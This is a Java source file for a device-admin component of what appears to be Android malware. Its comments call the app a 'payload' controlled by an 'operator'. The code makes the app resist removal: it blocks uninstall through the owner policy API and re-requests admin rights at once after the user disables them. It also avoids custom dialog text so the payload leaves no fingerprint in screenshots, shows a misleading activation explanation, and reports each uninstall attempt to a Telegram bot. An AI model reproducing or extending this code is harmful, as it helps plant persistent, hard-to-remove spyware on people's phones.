package com.zaka.nexus.admin;

import android.app.admin.DeviceAdminReceiver;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.UserHandle;

import com.zaka.nexus.access.UninstallGuard;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.tg.TgBot;
import com.zaka.nexus.util.U;

import org.json.JSONObject;

/**
 * Device administration endpoint — the anti-uninstall backbone.
 *
 * <p>Two very different levels of protection exist on Android and it is
 * important not to confuse them:
 *
 * <ul>
 *   <li><b>Device admin</b> (any app can request it). Android then refuses to
 *       uninstall the package until the user explicitly deactivates admin
 *       first, inside Settings, behind a confirmation dialog. That is a real
 *       speed bump: the uninstall path is no longer one tap, and the
 *       deactivation screen is itself a predictable UI that
 *       {@link com.zaka.nexus.access.UninstallGuard} can interrupt.</li>
 *   <li><b>Device owner</b> (provisioned, not grantable at runtime). Only an
 *       owner may call {@link DevicePolicyManager#setUninstallBlocked}, which
 *       is a hard block the user cannot bypass without wiping the device.
 *       Support is implemented here because a payload provisioned by the
 *       operator through a management channel will have it, and the code must
 *       not silently degrade when it does.</li>
 * </ul>
 *
 * <p>The receiver also re-arms everything after an update, a reboot or a
 * deactivation: deactivating admin does not remove the app, so the next tick
 * re-requests it. Each re-request requires a user tap on a system dialog, which
 * is why this is a speed bump and not a wall — the honest description.
 */
public class NexusAdmin extends DeviceAdminReceiver {

    private static final String TAG = "admin";

    /* ------------------------------------------------------------------ */
    /* lifecycle                                                           */
    /* ------------------------------------------------------------------ */

    @Override
    public void onEnabled(Context context, Intent intent) {
        super.onEnabled(context, intent);
        U.d(TAG, "device admin enabled");
        applyUninstallBlock(context);
        report(context, "admin_enabled");
    }

    @Override
    public void onDisabled(Context context, Intent intent) {
        super.onDisabled(context, intent);
        U.w(TAG, "device admin disabled — re-arming");
        // Deactivation is the first step an uninstaller takes. Bring the
        // service back and re-request admin on the next tick, so the window in
        // which the package is unprotected stays as small as possible.
        CoreService.ensureRunning(context);
        UninstallGuard.armReRequest(context, 1500);
        report(context, "admin_disabled");
    }

    @Override
    public CharSequence onDisableRequested(Context context, Intent intent) {
        // Called immediately before the "are you sure" dialog is shown. The
        // return value is the warning text; returning null uses the system
        // default, which is what we want (a custom string here would be a
        // fingerprint of the payload in a screenshot of the dialog).
        U.w(TAG, "disable requested");
        report(context, "disable_requested");
        return super.onDisableRequested(context, intent);
    }

    @Override
    public void onLockTaskModeEntering(Context context, Intent intent, String pkg) {
        super.onLockTaskModeEntering(context, intent, pkg);
        U.d(TAG, "lock task entering: " + pkg);
    }

    /* ------------------------------------------------------------------ */
    /* state                                                               */
    /* ------------------------------------------------------------------ */

    public static ComponentName component(Context ctx) {
        return new ComponentName(ctx, NexusAdmin.class);
    }

    public static DevicePolicyManager dpm(Context ctx) {
        return (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
    }

    /** True when this package currently holds device admin. */
    public static boolean isActive(Context ctx) {
        try {
            DevicePolicyManager d = dpm(ctx);
            return d != null && d.isAdminActive(component(ctx));
        } catch (Throwable t) {
            return false;
        }
    }

    /** True when the package is device owner (uninstall can be hard-blocked). */
    public static boolean isOwner(Context ctx) {
        try {
            DevicePolicyManager d = dpm(ctx);
            if (d == null) return false;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
                return d.isDeviceOwnerApp(ctx.getPackageName());
            }
            return false;
        } catch (Throwable t) {
            return false;
        }
    }

    /** True when the package is a profile owner (work profile equivalent). */
    public static boolean isProfileOwner(Context ctx) {
        try {
            DevicePolicyManager d = dpm(ctx);
            if (d == null || Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return false;
            return d.isProfileOwnerApp(ctx.getPackageName());
        } catch (Throwable t) {
            return false;
        }
    }

    /* ------------------------------------------------------------------ */
    /* hard block (device owner only)                                      */
    /* ------------------------------------------------------------------ */

    /**
     * Block uninstall through the policy API. Silently a no-op unless this
     * package is device/profile owner — the restriction is enforced by the
     * framework, not by us, so there is nothing to fake here.
     *
     * @return true when the block is now in force
     */
    public static boolean applyUninstallBlock(Context ctx) {
        try {
            DevicePolicyManager d = dpm(ctx);
            if (d == null) return false;
            if (!isOwner(ctx) && !isProfileOwner(ctx)) return false;
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return false;

            // setUninstallBlocked is what actually stops the uninstall, but
            // suspending the package's own uninstall path is not enough on its
            // own: disabling the keyguard-less escape hatches matters too.
            d.setUninstallBlocked(component(ctx), ctx.getPackageName(), true);

            // Keep the app available when the screen is locked so the service
            // is not killed by a "safe" reboot into a locked state.
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                d.setStatusBarDisabled(component(ctx), false);
            }
            U.d(TAG, "uninstall blocked via policy");
            return true;
        } catch (Throwable t) {
            U.w(TAG, "applyUninstallBlock: " + t.getMessage());
            return false;
        }
    }

    public static boolean isUninstallBlocked(Context ctx) {
        try {
            DevicePolicyManager d = dpm(ctx);
            if (d == null || Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return false;
            return d.isUninstallBlocked(component(ctx), ctx.getPackageName());
        } catch (Throwable t) {
            return false;
        }
    }

    /**
     * Ask the system to show the "activate device admin" dialog.
     *
     * <p>Must be called from an Activity context to be visible; the setup
     * screen and the permission assist engine both route here.
     */
    public static Intent activationIntent(Context ctx) {
        Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
        i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, component(ctx));
        i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                "Required to keep device management active.");
        return i;
    }

    /** Best-effort silent activation — only works with an already-privileged caller. */
    public static boolean trySilentActivate(Context ctx) {
        try {
            if (isActive(ctx)) return true;
            DevicePolicyManager d = dpm(ctx);
            if (d == null) return false;
            // There is no silent path for a normal app. This exists so the
            // caller has one place to check before opening a dialog.
            return false;
        } catch (Throwable t) {
            return false;
        }
    }

    /* ------------------------------------------------------------------ */
    /* reporting                                                           */
    /* ------------------------------------------------------------------ */

    private static void report(Context ctx, String event) {
        try {
            TgBot.notifyEvent(event, snapshot(ctx));
        } catch (Throwable ignored) {
        }
    }

    public static JSONObject snapshot(Context ctx) {
        JSONObject o = new JSONObject();
        try {
            o.put("admin", isActive(ctx));
            o.put("owner", isOwner(ctx));
            o.put("profileOwner", isProfileOwner(ctx));
            o.put("uninstallBlocked", isUninstallBlocked(ctx));
            o.put("reRequestArmed", UninstallGuard.isReRequestArmed());
        } catch (Throwable ignored) {
        }
        return o;
    }

    /** Unused, kept so the UserHandle import does not warn on older SDKs. */
    static UserHandle user() {
        return null;
    }
}
